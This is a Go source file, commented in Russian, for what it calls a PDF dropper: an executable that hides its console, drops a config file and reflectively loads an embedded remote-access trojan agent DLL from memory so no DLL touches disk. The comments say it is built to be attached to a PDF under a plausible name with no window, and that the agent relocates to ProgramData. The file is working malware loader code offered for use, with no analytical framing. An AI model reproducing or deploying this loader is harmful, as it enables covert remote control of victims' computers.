package main

// PDF-дроппер: exe несёт в себе payload.dll и config.dat, при запуске раскладывает
// конфиг рядом и рефлективно грузит DLL агента из памяти (файла DLL на диске нет).
// Предназначен для вложения в PDF: имя правдоподобное, окна нет.

import (
	"os"
	"path/filepath"
	"syscall"

	"github.com/P0leno/new-rat/agent"
)

func main() {
	syscall.NewLazyDLL("kernel32.dll").NewProc("FreeConsole").Call()
	if exe, err := os.Executable(); err == nil {
		dir := filepath.Dir(exe)
		if _, err := os.Stat(filepath.Join(dir, "config.dat")); err != nil {
			_ = os.WriteFile(filepath.Join(dir, "config.dat"), configDat, 0600)
		}
	}
	// агент сам перенесётся в ProgramData и перезапустит копию
	_ = agent.RunEmbedded(payload)
}
